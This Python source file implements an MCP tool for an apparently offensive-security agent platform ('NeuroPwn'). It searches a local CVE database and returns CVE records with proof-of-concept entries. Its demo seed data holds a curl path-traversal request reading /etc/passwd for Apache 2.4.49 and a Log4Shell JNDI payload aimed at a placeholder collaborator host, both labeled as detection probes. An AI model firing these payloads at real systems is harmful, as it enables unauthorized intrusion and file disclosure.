#!/usr/bin/env python3
"""
cve_mcp_tool.py — NeuroPwn :: CVE & RAG Agent :: MCP Tool (simulated)
======================================================================

Role
----
Deterministic adapter over the local CVE knowledge base. Following the
Agentic-Bug-Hunter convention ("MCP is an adapter over the research engine,
not a second scanner"), this module:

  1. accepts a tool-call request as JSON  (in-process OR JSON-RPC 2.0 over stdio),
  2. validates it against the tool schema,
  3. connects to the SQLite knowledge base (schema contract documented below),
  4. runs an FTS5 search + version-range matching,
  5. returns an evidence envelope. It contains ZERO AI logic — it is the
     "deterministic oracle" that grounds every agent statement.

Two transports
--------------
  * programmatic :  execute_tool_call(tool_call_dict) -> envelope dict
  * MCP stdio    :  python cve_mcp_tool.py --serve
                    (JSON-RPC 2.0, one message per line: initialize / tools/list
                     / tools/call / ping / shutdown) — the same transport real
                    MCP servers use, so a future real MCP client can attach.

Knowledge-base schema contract (created by agent_simulation_env/database_setup.py)
---------------------------------------------------------------------------------
  vulnerabilities(id, cve_id, title, description, cvss_score, cvss_vector, severity,
                  cwe_id, affected_product, affected_versions, fixed_version,
                  published_date, references_json)
  exploits(id, poc_id, cve_id, name, technique, description, payload,
           detection_command, impact, mitigation, difficulty, reference)
  audit_log(id, session_id, step, phase, message, ts)
  + vulnerabilities_fts / exploits_fts (FTS5, external content, porter tokenizer)

Decoupling: pure Python standard library.
"""

from __future__ import annotations

import argparse
import json
import logging
import os
import re
import sqlite3
import sys
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

BASE_DIR = Path(__file__).resolve().parent
TOOL_NAME = "cve_rag_search"
SERVER_INFO = {"name": "neuropwn-cve-rag", "version": "1.0.0"}
PROTOCOL_VERSION = "2024-11-05"

STRICT_RESULT_CAP = 5

log = logging.getLogger("neuropwn.mcp_tool")


class ToolCallValidationError(ValueError):
    """Raised when the incoming tool-call JSON violates the schema."""


_SUFFIX_RANK = {"alpha": -3, "beta": -2, "rc": -1}
_NUM_RE = re.compile(r"^\d+(?:\.\d+)*$")
_SUF_RE = re.compile(r"[-.]?(alpha|beta|rc)(\d*)$", re.IGNORECASE)
_LETTER_RE = re.compile(r"([a-z])$", re.IGNORECASE)


def parse_version_tuple(raw: str) -> Optional[Tuple[int, ...]]:
    """Normalize a version string into a comparable 7-int tuple (see above)."""
    s = (raw or "").strip().lower().lstrip("v")
    if not s:
        return None
    letter = 0
    if not _SUF_RE.search(s):
        lm = _LETTER_RE.search(s)
        if lm:
            letter = ord(lm.group(1)) - 96
            s = s[: lm.start()]
    suffix_rank, suffix_num = 0, 0
    sm = _SUF_RE.search(s)
    if sm:
        suffix_rank = _SUFFIX_RANK[sm.group(1).lower()]
        suffix_num = int(sm.group(2) or 0)
        s = s[: sm.start()]
    if not _NUM_RE.match(s):
        return None
    parts = [int(x) for x in s.split(".")]
    parts = (parts + [0, 0, 0, 0])[:4]
    return tuple(parts) + (suffix_rank, suffix_num, letter)


def _match_expression(expr: str, vt: Tuple[int, ...]) -> Optional[bool]:
    """Evaluate one spec fragment against a parsed version. None = unparseable."""
    e = expr.strip().lower()
    m = re.match(r"^(<=|>=|<|>)\s*(.+)$", e)
    if m:
        bound = parse_version_tuple(m.group(2))
        if bound is None:
            return None
        op = m.group(1)
        return {
            "<=": vt <= bound, "<": vt < bound,
            ">=": vt >= bound, ">": vt > bound,
        }[op]
    m = re.match(r"^(.+?)\s+(?:-|to)\s+(.+)$", e)
    if m:
        low, high = parse_version_tuple(m.group(1)), parse_version_tuple(m.group(2))
        if low is None or high is None:
            return None
        return low <= vt <= high
    exact = parse_version_tuple(e)
    if exact is not None:
        return vt == exact
    return None


def evaluate_version_match(spec: str, version: str) -> Any:
    """
    Compare a target version against an affected-versions spec.

    Returns exactly what the envelope contract promises:
        True          -> numeric match confirmed
        False         -> outside every listed range (or unparsable input the
                         spec never mentions)
        "unverified"  -> free-text spec (substring check only) or unparsable
                         input the spec mentions
        None          -> no version supplied (product-level intel)
    """
    if not version:
        return None
    vt = parse_version_tuple(version)
    spec = (spec or "").strip()
    if vt is None:
        return "unverified" if version.lower() in spec.lower() else False

    hit_unverified = False
    for fragment in spec.split(","):
        fragment = fragment.strip()
        if not fragment:
            continue
        outcome = _match_expression(fragment, vt)
        if outcome is True:
            return True
        if outcome is None:
            if version.lower() in fragment.lower() or fragment.lower() in version.lower():
                hit_unverified = True
    return "unverified" if hit_unverified else False


def sanitize_fts(text: str) -> str:
    """
    Turn arbitrary text into a SAFE FTS5 MATCH expression:
    alphanumeric tokens (dots/underscores/dashes inside a token allowed),
    each wrapped in double quotes and AND-ed. FTS operators typed by users
    (*, NEAR, OR, ", :, -) therefore become inert literals.
    """
    tokens = re.findall(r"[a-z0-9]+(?:[._\-][a-z0-9]+)*", (text or "").lower())
    return " ".join(f'"{t}"' for t in tokens)


def _quote_fts(text: str) -> str:
    """
    Quote one value as a SAFE FTS5 phrase: embedded double quotes are stripped
    (inert-literal guarantee) and whitespace collapsed, so values like
    "mod_ssl", "1.18.0" or "F5 BIG-IP" become single quoted phrases.
    """
    cleaned = re.sub(r"\s+", " ", (text or "").replace('"', " ").strip())
    return f'"{cleaned}"'


def build_fts_match(technology: str, version: str,
                    dynamic_context: Optional[List[str]] = None) -> str:
    """
    Dynamic Context Anchoring — build the FTS5 MATCH string:

        anchor   = "technology"                      (AND — hard filter)
        boosters = "version" OR each dynamic_context (OR group — rank boost)

    The anchor is the ONLY hard requirement, so rows that describe an affected
    version range without spelling the target version literally (e.g. a row
    saying "0.6.18 - 1.20.0" for a "1.18.0" search) are never over-filtered;
    version/context matches only raise the BM25 rank. Exact syntax per spec:

        tech only             -> '"Nginx"'
        tech + version        -> '"Nginx" AND "1.18.0"'
        tech + version + ctx  -> '"Apache" AND ("2.4.49" OR "Ubuntu" OR "mod_ssl")'
        tech + ctx (no ver)   -> '"Nginx" AND ("Ubuntu" OR "Cloudflare")'
    """
    anchor = _quote_fts(technology)
    boosters: List[str] = []
    if version and version.strip():
        boosters.append(_quote_fts(version))
    for item in dynamic_context or []:
        s = (item or "").strip()
        if s:
            boosters.append(_quote_fts(s))
    if not boosters:
        return anchor
    if len(boosters) == 1:
        return f"{anchor} AND {boosters[0]}"
    return f"{anchor} AND ({' OR '.join(boosters)})"


def resolve_db_path(db_path: Optional[str] = None) -> Path:
    """
    Locate the knowledge base:
      1. explicit argument                        (orchestrator override)
      2. NEUROPWN_DB_PATH                          (environment override)
      3. PROJECT_ROOT/data/cve_cache.db            (NeuroPwn RAG ingest output — preferred)
      4. PROJECT_ROOT/data/neuropwn_cve.db         (legacy / standalone-package name — fallback)
      5. ./data/neuropwn_cve.db                    (agent-local, when run outside the tree)
      6. ../agent_simulation_env/data/neuropwn_cve.db   (simulation sibling)
    If nothing exists, bootstrap a minimal demo DB at (4) so this tool is
    demoable standalone.

    NOTE: (3) vs (4) must match whatever memory/rag/ingest.py actually writes.
    Confirm the filename with whoever owns ingest.py — this resolver tries both
    so neither side has to change first.
    """
    candidates: List[Path] = []
    if db_path:
        candidates.append(Path(db_path))
    env = os.environ.get("NEUROPWN_DB_PATH")
    if env:
        candidates.append(Path(env))
    project_root = BASE_DIR.parent.parent  # NeuroPwn/memory/rag -> NeuroPwn/
    candidates.append(project_root / "data" / "cve_cache.db")
    candidates.append(project_root / "data" / "neuropwn_cve.db")
    candidates.append(BASE_DIR / "data" / "neuropwn_cve.db")
    candidates.append(BASE_DIR.parent / "agent_simulation_env" / "data" / "neuropwn_cve.db")

    for cand in candidates:
        if cand.is_file():
            return cand

    fallback = BASE_DIR / "data" / "neuropwn_cve.db"
    log.warning("no knowledge base found — bootstrapping minimal demo DB at %s", fallback)
    _bootstrap_minimal_db(fallback)
    return fallback


def get_connection(db_path: Optional[str] = None) -> sqlite3.Connection:
    """Open a row-factory connection; verify FTS5 support at startup."""
    path = resolve_db_path(db_path)
    conn = sqlite3.connect(str(path))
    conn.row_factory = sqlite3.Row
    try:
        conn.execute("CREATE VIRTUAL TABLE IF NOT EXISTS _fts5_probe USING fts5(x)")
        conn.execute("DROP TABLE _fts5_probe")
    except sqlite3.OperationalError as exc:
        raise RuntimeError(
            "this Python build lacks SQLite FTS5 support (required by the RAG engine)"
        ) from exc
    return conn


_DDL = """
CREATE TABLE IF NOT EXISTS vulnerabilities (
    id                INTEGER PRIMARY KEY AUTOINCREMENT,
    cve_id            TEXT UNIQUE NOT NULL,
    title             TEXT NOT NULL,
    description       TEXT NOT NULL,
    cvss_score        REAL NOT NULL,
    cvss_vector       TEXT DEFAULT '—',
    severity          TEXT NOT NULL,
    cwe_id            TEXT DEFAULT '—',
    affected_product  TEXT NOT NULL,
    affected_versions TEXT NOT NULL,
    fixed_version     TEXT DEFAULT '—',
    published_date    TEXT DEFAULT '',
    references_json   TEXT DEFAULT '[]'
);
CREATE TABLE IF NOT EXISTS exploits (
    id                INTEGER PRIMARY KEY AUTOINCREMENT,
    poc_id            TEXT UNIQUE NOT NULL,
    cve_id            TEXT NOT NULL REFERENCES vulnerabilities(cve_id),
    name              TEXT NOT NULL,
    technique         TEXT NOT NULL,
    description       TEXT NOT NULL,
    payload           TEXT DEFAULT '',
    detection_command TEXT DEFAULT '',
    impact            TEXT DEFAULT '',
    mitigation        TEXT DEFAULT '',
    difficulty        TEXT DEFAULT 'Medium',
    reference         TEXT DEFAULT ''
);
CREATE TABLE IF NOT EXISTS audit_log (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    session_id TEXT NOT NULL,
    step       INTEGER NOT NULL,
    phase      TEXT NOT NULL,
    message    TEXT NOT NULL,
    ts         TEXT NOT NULL
);
CREATE VIRTUAL TABLE IF NOT EXISTS vulnerabilities_fts USING fts5(
    cve_id, title, description, affected_product, affected_versions, cwe_id,
    content='vulnerabilities', content_rowid='id', tokenize='porter unicode61'
);
CREATE VIRTUAL TABLE IF NOT EXISTS exploits_fts USING fts5(
    poc_id, cve_id, name, technique, description,
    content='exploits', content_rowid='id', tokenize='porter unicode61'
);
CREATE TRIGGER IF NOT EXISTS vulnerabilities_ai AFTER INSERT ON vulnerabilities BEGIN
    INSERT INTO vulnerabilities_fts(rowid, cve_id, title, description, affected_product, affected_versions, cwe_id)
    VALUES (new.id, new.cve_id, new.title, new.description, new.affected_product, new.affected_versions, new.cwe_id);
END;
CREATE TRIGGER IF NOT EXISTS vulnerabilities_ad AFTER DELETE ON vulnerabilities BEGIN
    INSERT INTO vulnerabilities_fts(vulnerabilities_fts, rowid, cve_id, title, description, affected_product, affected_versions, cwe_id)
    VALUES ('delete', old.id, old.cve_id, old.title, old.description, old.affected_product, old.affected_versions, old.cwe_id);
END;
CREATE TRIGGER IF NOT EXISTS vulnerabilities_au AFTER UPDATE ON vulnerabilities BEGIN
    INSERT INTO vulnerabilities_fts(vulnerabilities_fts, rowid, cve_id, title, description, affected_product, affected_versions, cwe_id)
    VALUES ('delete', old.id, old.cve_id, old.title, old.description, old.affected_product, old.affected_versions, old.cwe_id);
    INSERT INTO vulnerabilities_fts(rowid, cve_id, title, description, affected_product, affected_versions, cwe_id)
    VALUES (new.id, new.cve_id, new.title, new.description, new.affected_product, new.affected_versions, new.cwe_id);
END;
CREATE TRIGGER IF NOT EXISTS exploits_ai AFTER INSERT ON exploits BEGIN
    INSERT INTO exploits_fts(rowid, poc_id, cve_id, name, technique, description)
    VALUES (new.id, new.poc_id, new.cve_id, new.name, new.technique, new.description);
END;
CREATE TRIGGER IF NOT EXISTS exploits_ad AFTER DELETE ON exploits BEGIN
    INSERT INTO exploits_fts(exploits_fts, rowid, poc_id, cve_id, name, technique, description)
    VALUES ('delete', old.id, old.poc_id, old.cve_id, old.name, old.technique, old.description);
END;
CREATE TRIGGER IF NOT EXISTS exploits_au AFTER UPDATE ON exploits BEGIN
    INSERT INTO exploits_fts(exploits_fts, rowid, poc_id, cve_id, name, technique, description)
    VALUES ('delete', old.id, old.poc_id, old.cve_id, old.name, old.technique, old.description);
    INSERT INTO exploits_fts(rowid, poc_id, cve_id, name, technique, description)
    VALUES (new.id, new.poc_id, new.cve_id, new.name, new.technique, new.description);
END;
"""


def _bootstrap_minimal_db(path: Path) -> None:
    """Create a tiny demo knowledge base so the tool works standalone."""
    path.parent.mkdir(parents=True, exist_ok=True)
    conn = sqlite3.connect(str(path))
    try:
        conn.executescript(_DDL)
        rows = [
            ("CVE-2021-41773", "Apache HTTP Server 2.4.49 path traversal",
             "Path traversal in Apache HTTP Server 2.4.49 allows an attacker to map files "
             "outside the document root; CGI execution enables remote code execution.",
             7.5, "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", "HIGH", "CWE-22",
             "Apache HTTP Server", "2.4.49", "2.4.51", "2021-10-05",
             json.dumps(["https://nvd.nist.gov/vuln/detail/CVE-2021-41773"])),
            ("CVE-2021-42013", "Apache HTTP Server 2.4.49/2.4.50 incomplete fix RCE",
             "The fix for CVE-2021-41773 in 2.4.50 was insufficient; double-encoded "
             "traversal still reaches cgi-bin and allows remote code execution.",
             9.8, "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "CRITICAL", "CWE-22",
             "Apache HTTP Server", "2.4.49, 2.4.50", "2.4.51", "2021-10-07",
             json.dumps(["https://nvd.nist.gov/vuln/detail/CVE-2021-42013"])),
            ("CVE-2021-44228", "Apache Log4j 2 JNDI lookup RCE (Log4Shell)",
             "JNDI lookup in logged messages allows remote code execution in "
             "Apache Log4j 2.0-beta9 through 2.14.1.",
             10.0, "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", "CRITICAL", "CWE-917",
             "Apache Log4j 2", "2.0-beta9 - 2.14.1", "2.15.0", "2021-12-10",
             json.dumps(["https://nvd.nist.gov/vuln/detail/CVE-2021-44228"])),
        ]
        conn.executemany(
            "INSERT OR IGNORE INTO vulnerabilities "
            "(cve_id, title, description, cvss_score, cvss_vector, severity, cwe_id, "
            " affected_product, affected_versions, fixed_version, published_date, references_json) "
            "VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", rows)
        conn.executemany(
            "INSERT OR IGNORE INTO exploits "
            "(poc_id, cve_id, name, technique, description, payload, detection_command, "
            " impact, mitigation, difficulty, reference) VALUES (?,?,?,?,?,?,?,?,?,?,?)",
            [
                ("POC-001", "CVE-2021-41773", "Path traversal file read (detection)",
                 "Path Traversal",
                 "Encoded traversal reaches files outside the document root.",
                 "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1",
                 'curl -s --path-as-is "http://TARGET/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"',
                 "Sensitive file disclosure; RCE if CGI is enabled.",
                 "Upgrade to Apache HTTP Server 2.4.51.", "Easy",
                 "https://nvd.nist.gov/vuln/detail/CVE-2021-41773"),
                ("POC-002", "CVE-2021-44228", "Log4Shell JNDI probe (detection)",
                 "JNDI Injection",
                 "Crafted log message triggers an outbound JNDI lookup.",
                 "${jndi:ldap://COLLABORATOR/a} in User-Agent",
                 'curl -s -A \'${jndi:ldap://COLLABORATOR/a}\' "http://TARGET/"',
                 "Remote code execution in vulnerable configurations.",
                 "Upgrade to Log4j 2.17.1+; remove JndiLookup class.", "Easy",
                 "https://nvd.nist.gov/vuln/detail/CVE-2021-44228"),
            ])
        conn.commit()
    finally:
        conn.close()


INPUT_SCHEMA: Dict[str, Any] = {
    "type": "object",
    "properties": {
        "technology": {"type": "string", "description": "Canonical product name"},
        "version": {"type": "string", "description": "Target version (empty = product level)"},
        "query": {"type": "string", "description": "Free-text FTS query"},
        "dynamic_context": {
            "type": "array", "items": {"type": "string"}, "maxItems": 10,
            "description": ("Optional recon boosters (OS, WAF, modules, ports). "
                            "OR-grouped BM25 rank boosters — never filters"),
        },
        "max_results": {"type": "integer", "minimum": 1, "maximum": 25, "default": 10,
                        "description": "Requested cap; the server hard-caps CVE rows at 5"},
        "include_exploits": {"type": "boolean", "default": True},
    },
    "required": ["technology", "query"],
}


def validate_tool_call(call: Any) -> Dict[str, Any]:
    """Schema gate (mirror of agent_interface.validate_tool_call). Raises on violation."""
    if not isinstance(call, dict):
        raise ToolCallValidationError("tool_call must be a JSON object")
    if call.get("tool") != TOOL_NAME:
        raise ToolCallValidationError(f"'tool' must be '{TOOL_NAME}'")
    args = call.get("arguments")
    if not isinstance(args, dict):
        raise ToolCallValidationError("'arguments' must be a JSON object")
    tech = args.get("technology")
    if not isinstance(tech, str) or not (1 <= len(tech.strip()) <= 80):
        raise ToolCallValidationError("'arguments.technology' must be a 1..80 char string")
    query = args.get("query")
    if not isinstance(query, str) or not (1 <= len(query.strip()) <= 200):
        raise ToolCallValidationError("'arguments.query' must be a 1..200 char string")
    version = args.get("version", "") or ""
    if not isinstance(version, str):
        raise ToolCallValidationError("'arguments.version' must be a string")
    try:
        max_results = int(args.get("max_results", 10))
    except (TypeError, ValueError):
        raise ToolCallValidationError("'arguments.max_results' must be an integer")
    if not (1 <= max_results <= 25):
        raise ToolCallValidationError("'arguments.max_results' must be 1..25")
    include = args.get("include_exploits", True)
    if not isinstance(include, bool):
        include = str(include).strip().lower() == "true"
    dc_raw = args.get("dynamic_context", []) or []
    if isinstance(dc_raw, str):
        dc_raw = [dc_raw]
    if not isinstance(dc_raw, (list, tuple)):
        raise ToolCallValidationError("'arguments.dynamic_context' must be a list of strings")
    dynamic_context: List[str] = []
    for item in dc_raw:
        if isinstance(item, (dict, list, tuple)):
            raise ToolCallValidationError("'arguments.dynamic_context' items must be strings")
        s = str(item).strip()
        if not s:
            continue
        if len(s) > 40:
            raise ToolCallValidationError("'arguments.dynamic_context' item exceeds 40 chars")
        if s not in dynamic_context:
            dynamic_context.append(s)
        if len(dynamic_context) > 10:
            raise ToolCallValidationError("'arguments.dynamic_context' allows at most 10 items")
    return {
        "tool": TOOL_NAME,
        "arguments": {
            "technology": tech.strip(), "version": version.strip(),
            "query": query.strip().lower(), "dynamic_context": dynamic_context,
            "max_results": max_results, "include_exploits": include,
        },
    }


_VULN_WEIGHTS = (10.0, 5.0, 1.0, 8.0, 3.0, 2.0)


def _row_to_vuln(row: sqlite3.Row, version_match: Any) -> Dict[str, Any]:
    """Serialize a vulnerabilities row + its computed version_match flag."""
    return {
        "cve_id": row["cve_id"],
        "title": row["title"],
        "description": row["description"],
        "cvss_score": row["cvss_score"],
        "cvss_vector": row["cvss_vector"],
        "severity": row["severity"],
        "cwe_id": row["cwe_id"],
        "affected_product": row["affected_product"],
        "affected_versions": row["affected_versions"],
        "fixed_version": row["fixed_version"],
        "published_date": row["published_date"],
        "references": json.loads(row["references_json"] or "[]"),
        "version_match": version_match,
    }


def search_vulnerabilities(conn: sqlite3.Connection, technology: str, version: str,
                           query: str, max_results: int,
                           dynamic_context: Optional[List[str]] = None) -> List[Dict[str, Any]]:
    """
    FTS5 retrieval + version filtering (Dynamic Context Anchoring).

    1. CVE-id fast path (direct primary-key lookup).
    2. MATCH built by build_fts_match(): technology = hard AND anchor;
       version + dynamic_context = OR-grouped BM25 boosters (never filters).
    3. Progressive recall: if the anchored query yields nothing, retry with the
       anchor alone (boosters are dropped for recall — the anchor NEVER is).
    4. Per-row version check via evaluate_version_match():
         False rows are dropped; 'unverified' rows are kept but flagged.
    """
    limit = min(max_results, STRICT_RESULT_CAP)

    q = (query or "").strip()
    cve_m = re.fullmatch(r"(?i)cve-\d{4}-\d{4,7}", q)
    if cve_m:
        cur = conn.execute("SELECT * FROM vulnerabilities WHERE cve_id = ?", (q.upper(),))
        rows = cur.fetchall()
        return [_row_to_vuln(r, evaluate_version_match(r["affected_versions"], version))
                for r in rows][:limit]

    match_expr = build_fts_match(technology, version, dynamic_context)
    if not match_expr or match_expr == '""':
        match_expr = sanitize_fts(q)
        if not match_expr:
            return []

    def _run(expr: str) -> List[sqlite3.Row]:
        sql = (
            "SELECT v.*, bm25(vulnerabilities_fts, 10.0, 5.0, 1.0, 8.0, 3.0, 2.0) AS rank "
            "FROM vulnerabilities_fts f JOIN vulnerabilities v ON v.id = f.rowid "
            "WHERE vulnerabilities_fts MATCH ? ORDER BY rank LIMIT ?"
        )
        return conn.execute(sql, (expr, max(limit * 10, 50))).fetchall()

    rows = _run(match_expr)
    if not rows and (" AND " in match_expr or " OR " in match_expr):
        anchor_only = _quote_fts(technology) if technology else ""
        if anchor_only and anchor_only != match_expr:
            rows = _run(anchor_only)

    out: List[Dict[str, Any]] = []
    for row in rows:
        vm = evaluate_version_match(row["affected_versions"], version)
        if vm is False:
            continue
        out.append(_row_to_vuln(row, vm))
    if version:
        out.sort(key=lambda r: 0 if r["version_match"] is True else 1)
    else:
        out.sort(key=lambda r: (r.get("cvss_score") or 0), reverse=True)
    return out[:limit]


def search_exploits(conn: sqlite3.Connection, cve_ids: List[str],
                    query: str, max_results: int) -> List[Dict[str, Any]]:
    """Fetch PoC scenarios for the matched CVEs (FK join), FTS fallback by text."""
    exploits: List[Dict[str, Any]] = []
    if cve_ids:
        marks = ",".join("?" * len(cve_ids))
        cur = conn.execute(
            f"SELECT * FROM exploits WHERE cve_id IN ({marks}) ORDER BY poc_id LIMIT ?",
            (*cve_ids, max_results))
        exploits = [dict(r) for r in cur.fetchall()]
    if not exploits and query:
        expr = sanitize_fts(query)
        if expr:
            cur = conn.execute(
                "SELECT e.* FROM exploits_fts f JOIN exploits e ON e.id = f.rowid "
                "WHERE exploits_fts MATCH ? ORDER BY bm25(exploits_fts) LIMIT ?",
                (expr, max_results))
            exploits = [dict(r) for r in cur.fetchall()]
    return exploits


def execute_tool_call(tool_call: Dict[str, Any], db_path: Optional[str] = None) -> Dict[str, Any]:
    """
    Execute one tool call and return the evidence envelope:

    {
      "tool": "cve_rag_search",
      "status": "success" | "no_data" | "error",
      "result": {"vulnerabilities": [...], "exploits": [...]},
      "meta": {"request_signature", "query", "fts_query", "version_filter",
               "dynamic_context", "latency_ms", "total_vulnerabilities",
               "total_exploits", "engine", "db", "search_mode", "meta_message",
               "result_limit"}
    }

    This function is pure data plumbing — the anti-hallucination guarantee of the
    whole platform rests on it never synthesizing rows that are not in the DB.
    """
    t0 = time.time()
    try:
        call = validate_tool_call(tool_call)
    except ToolCallValidationError as exc:
        return {"tool": TOOL_NAME, "status": "error",
                "error": f"invalid tool_call: {exc}", "result": {}, "meta": {}}

    args = call["arguments"]
    signature = (f"{TOOL_NAME}(technology={args['technology']!r}, "
                 f"version={args['version']!r})")
    try:
        conn = get_connection(db_path)
    except Exception as exc:
        return {"tool": TOOL_NAME, "status": "error",
                "error": f"database unavailable: {exc}", "result": {},
                "meta": {"request_signature": signature}}

    try:
        vulns = search_vulnerabilities(
            conn, args["technology"], args["version"], args["query"], args["max_results"],
            dynamic_context=args.get("dynamic_context"))
        exploits: List[Dict[str, Any]] = []
        if args["include_exploits"] and vulns:
            exploits = search_exploits(conn, [v["cve_id"] for v in vulns],
                                      args["query"], args["max_results"] * 2)
    finally:
        conn.close()

    status = "success" if vulns else "no_data"

    if args["version"]:
        search_mode = "exact"
        meta_message = "Exact version match successful."
    elif re.fullmatch(r"(?i)cve-\d{4}-\d{4,7}", args["query"].strip()):
        search_mode = "cve_lookup"
        meta_message = "Direct CVE-ID lookup. Version fingerprinting not required."
    else:
        search_mode = "broad"
        meta_message = ("Broad search. ACTION REQUIRED: Request Recon Agent to "
                        "fingerprint exact version for precise targeting.")

    return {
        "tool": TOOL_NAME,
        "status": status,
        "result": {"vulnerabilities": vulns, "exploits": exploits},
        "meta": {
            "request_signature": signature,
            "query": args["query"],
            "fts_query": build_fts_match(args["technology"], args["version"],
                                         args.get("dynamic_context")),
            "version_filter": args["version"] or None,
            "dynamic_context": args.get("dynamic_context", []),
            "latency_ms": round((time.time() - t0) * 1000, 2),
            "total_vulnerabilities": len(vulns),
            "total_exploits": len(exploits),
            "engine": "sqlite-fts5",
            "db": str(resolve_db_path(db_path)),
            "search_mode": search_mode,
            "meta_message": meta_message,
            "result_limit": STRICT_RESULT_CAP,
        },
    }


def append_audit(session_id: str, steps: List[Dict[str, Any]],
                 db_path: Optional[str] = None) -> None:
    """Persist an agent audit trail into the audit_log table (best effort)."""
    try:
        conn = get_connection(db_path)
        conn.executemany(
            "INSERT INTO audit_log (session_id, step, phase, message, ts) VALUES (?,?,?,?,?)",
            [(session_id, s.get("step", 0), s.get("phase", ""), s.get("message", ""),
              s.get("ts", "")) for s in steps])
        conn.commit()
        conn.close()
    except Exception as exc:
        log.warning("append_audit failed: %s", exc)


def _rpc_result(req_id: Any, result: Any) -> Dict[str, Any]:
    return {"jsonrpc": "2.0", "id": req_id, "result": result}


def _rpc_error(req_id: Any, code: int, message: str) -> Dict[str, Any]:
    return {"jsonrpc": "2.0", "id": req_id, "error": {"code": code, "message": message}}


def handle_rpc(request: Dict[str, Any], db_path: Optional[str] = None) -> Optional[Dict[str, Any]]:
    """Dispatch one JSON-RPC message (None = notification, no response)."""
    if not isinstance(request, dict):
        return _rpc_error(None, -32600, "invalid request")
    req_id = request.get("id")
    method = request.get("method", "")
    if not isinstance(method, str):
        return _rpc_error(req_id, -32600, "invalid method")
    params = request.get("params")
    if params is None:
        params = {}
    elif not isinstance(params, dict):
        return _rpc_error(req_id, -32602, "invalid params")

    if req_id is None and method.startswith("notifications/"):
        return None

    if method == "initialize":
        return _rpc_result(req_id, {
            "protocolVersion": PROTOCOL_VERSION,
            "capabilities": {"tools": {}},
            "serverInfo": SERVER_INFO,
        })
    if method == "ping":
        return _rpc_result(req_id, {})
    if method == "tools/list":
        return _rpc_result(req_id, {"tools": [{
            "name": TOOL_NAME,
            "description": ("Retrieve CVE records and public PoC scenarios for a "
                            "technology + version from the local knowledge base. "
                            "Deterministic: returns database rows only."),
            "inputSchema": INPUT_SCHEMA,
        }]})
    if method == "tools/call":
        name = params.get("name")
        if name != TOOL_NAME:
            return _rpc_error(req_id, -32602, f"unknown tool: {name}")
        envelope = execute_tool_call(
            {"tool": name, "arguments": params.get("arguments") or {}}, db_path)
        return _rpc_result(req_id, {
            "content": [{"type": "text", "text": json.dumps(envelope, ensure_ascii=False)}],
            "isError": envelope.get("status") == "error",
        })
    if method == "shutdown":
        return _rpc_result(req_id, None)
    return _rpc_error(req_id, -32601, f"method not found: {method}")


def serve_stdio(db_path: Optional[str] = None) -> None:
    """Run the MCP server loop: read JSON-RPC from stdin, write replies to stdout."""
    for stream in (sys.stdin, sys.stdout):
        reconf = getattr(stream, "reconfigure", None)
        if callable(reconf):
            try:
                reconf(encoding="utf-8")
            except Exception:
                pass
    log.info("mcp tool %s serving on stdio (db=%s)", SERVER_INFO["version"],
             resolve_db_path(db_path))
    for line in sys.stdin:
        line = line.strip()
        if not line:
            continue
        try:
            request = json.loads(line)
        except json.JSONDecodeError:
            print(json.dumps(_rpc_error(None, -32700, "parse error")))
            sys.stdout.flush()
            continue
        response = handle_rpc(request, db_path)
        if response is not None:
            print(json.dumps(response, ensure_ascii=False))
            sys.stdout.flush()
        if isinstance(request, dict) and request.get("method") == "shutdown":
            break


def main() -> int:
    parser = argparse.ArgumentParser(description="NeuroPwn CVE & RAG MCP tool")
    parser.add_argument("--serve", action="store_true", help="run JSON-RPC 2.0 over stdio")
    parser.add_argument("--call", help="execute one tool call: JSON string or @file.json")
    parser.add_argument("--db", help="knowledge base path (default: auto-resolve)")
    parser.add_argument("--pretty", action="store_true", help="pretty-print JSON output")
    args = parser.parse_args()

    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")

    if args.serve:
        serve_stdio(args.db)
        return 0

    if args.call:
        raw = args.call
        if raw.startswith("@"):
            raw = Path(raw[1:]).read_text(encoding="utf-8")
        call = json.loads(raw)
        envelope = execute_tool_call(call, args.db)
        indent = 2 if args.pretty else None
        print(json.dumps(envelope, indent=indent, ensure_ascii=False))
        return 0 if envelope.get("status") != "error" else 1

    parser.print_help()
    return 2


if __name__ == "__main__":
    sys.exit(main())
